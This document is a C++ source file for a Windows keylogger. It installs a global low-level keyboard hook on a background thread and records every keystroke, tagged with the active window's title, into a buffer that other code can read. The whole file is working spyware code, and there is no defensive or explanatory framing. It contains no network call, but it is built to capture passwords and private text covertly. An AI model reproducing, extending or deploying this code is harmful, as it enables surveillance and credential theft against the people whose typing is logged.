#include "keylogger.h"
#include <windows.h>
#include <string>
#include <mutex>
#include <thread>

HHOOK hKeyboardHook = NULL;
std::string keylogBuffer = "";
std::mutex keylogMutex;
bool isKeylogging = false;
std::string currentActiveWindow = "Unknown";

// Helper to get active window title
std::string GetActiveWindowTitle() {
    HWND hwnd = GetForegroundWindow();
    if (hwnd == NULL) return "Unknown";

    wchar_t wTitle[256];
    GetWindowTextW(hwnd, wTitle, 256);

    // Convert wchar_t to std::string (UTF-8)
    int size_needed = WideCharToMultiByte(CP_UTF8, 0, wTitle, -1, NULL, 0, NULL, NULL);
    if (size_needed <= 0) return "Unknown";
    
    std::string strTo(size_needed - 1, 0);
    WideCharToMultiByte(CP_UTF8, 0, wTitle, -1, &strTo[0], size_needed, NULL, NULL);
    
    if (strTo.empty()) return "Unknown";
    return strTo;
}

LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION && (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN)) {
        KBDLLHOOKSTRUCT* pKeyBoard = (KBDLLHOOKSTRUCT*)lParam;
        DWORD vkCode = pKeyBoard->vkCode;
        
        std::lock_guard<std::mutex> lock(keylogMutex);

        // Check if active window changed
        std::string activeWin = GetActiveWindowTitle();
        if (activeWin != currentActiveWindow) {
            currentActiveWindow = activeWin;
            keylogBuffer += "\n\n[Window: " + currentActiveWindow + "]\n";
        }
        
        if (vkCode == VK_RETURN) keylogBuffer += "\n";
        else if (vkCode == VK_SPACE) keylogBuffer += " ";
        else if (vkCode == VK_TAB) keylogBuffer += "[TAB]";
        else if (vkCode == VK_BACK) keylogBuffer += "[BACKSPACE]";
        else if (vkCode == VK_SHIFT || vkCode == VK_LSHIFT || vkCode == VK_RSHIFT) return CallNextHookEx(hKeyboardHook, nCode, wParam, lParam); // Skip shift
        else if (vkCode == VK_CONTROL || vkCode == VK_LCONTROL || vkCode == VK_RCONTROL) return CallNextHookEx(hKeyboardHook, nCode, wParam, lParam); // Skip ctrl
        else if (vkCode == VK_MENU) return CallNextHookEx(hKeyboardHook, nCode, wParam, lParam); // Skip alt
        else if (vkCode == VK_CAPITAL) keylogBuffer += "[CAPS]";
        else {
            // Get actual character
            BYTE keyboardState[256];
            GetKeyboardState(keyboardState);
            char key[5] = {0};
            WORD ascii;
            if (ToAscii(vkCode, pKeyBoard->scanCode, keyboardState, &ascii, 0) == 1) {
                char c = (char)ascii;
                // Only add printable characters
                if (c >= 32 && c <= 126) {
                    keylogBuffer += c;
                }
            }
        }
    }
    return CallNextHookEx(hKeyboardHook, nCode, wParam, lParam);
}

void KeyloggerThread() {
    hKeyboardHook = SetWindowsHookExW(WH_KEYBOARD_LL, KeyboardProc, GetModuleHandle(NULL), 0);
    MSG msg;
    while (isKeylogging && GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }
    if (hKeyboardHook) {
        UnhookWindowsHookEx(hKeyboardHook);
        hKeyboardHook = NULL;
    }
}

void StartKeylogger() {
    if (isKeylogging) return;
    isKeylogging = true;
    std::thread(KeyloggerThread).detach();
}

void StopKeylogger() {
    isKeylogging = false;
    if (hKeyboardHook) {
        UnhookWindowsHookEx(hKeyboardHook);
        hKeyboardHook = NULL;
    }
}

std::string GetKeystrokes() {
    std::lock_guard<std::mutex> lock(keylogMutex);
    return keylogBuffer;
}

void ClearKeystrokes() {
    std::lock_guard<std::mutex> lock(keylogMutex);
    keylogBuffer.clear();
    currentActiveWindow = "Unknown";
}